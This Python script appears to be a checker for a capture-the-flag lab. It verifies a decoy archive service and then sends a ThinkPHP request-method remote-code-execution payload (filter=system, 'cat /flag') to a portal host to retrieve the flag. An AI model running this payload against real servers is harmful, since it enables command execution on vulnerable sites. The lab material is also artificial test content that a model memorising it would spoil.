#!/usr/bin/env python3
import argparse
import http.client
import ipaddress
import json
import re

HEX64 = re.compile(r"\b[0-9a-f]{64}\b")
RCE_BODY = "_method=__construct&filter%5B%5D=system&method=get&server%5BREQUEST_METHOD%5D=cat%20/flag"


def require(name, condition):
    if not condition:
        raise RuntimeError(name)
    print(f"[PASS] {name}", flush=True)


def request(host, port, path, *, method="GET", body=None, headers=None):
    connection = http.client.HTTPConnection(host, port, timeout=30)
    try:
        connection.request(method, path, body=body, headers=headers or {})
        response = connection.getresponse()
        return response.status, response.read().decode(errors="replace")
    finally:
        connection.close()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("portal_ip")
    parser.add_argument("--archive-ip")
    args = parser.parse_args()
    portal = str(ipaddress.IPv4Address(args.portal_ip))
    if portal.split(".")[-1] != "10":
        raise SystemExit("portal_ip must be the team /24 .10 address")
    archive = args.archive_ip or ".".join(portal.split(".")[:3]) + ".20"
    archive = str(ipaddress.IPv4Address(archive))

    status, body = request(archive, 8081, "/")
    decoy_match = HEX64.search(body)
    require("archive returns one historical verification value", status == 200 and decoy_match is not None)
    require(
        "archive exposes immediate offline-copy signals",
        all(marker in body for marker in (
            "Offline Archive",
            "Isolated Copy",
            "Last synchronized: 2023-04-17",
            "Archive verification sample only",
        )),
    )
    decoy = decoy_match.group(0)
    status, health = request(archive, 8081, "/health")
    require("archive health check does not expose the decoy", status == 200 and decoy not in health)

    status, output = request(
        portal,
        80,
        "/index.php?s=captcha",
        method="POST",
        body=RCE_BODY,
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "sysfield-l1-archive-checkin"},
    )
    flag_match = HEX64.search(output)
    require("ThinkPHP request-method RCE returns the formal flag", flag_match is not None)
    flag = flag_match.group(0)
    require("formal flag is distinct from the decoy", flag != decoy)
    print("FLAGS_JSON " + json.dumps({"flag": flag}, sort_keys=True), flush=True)


if __name__ == "__main__":
    main()
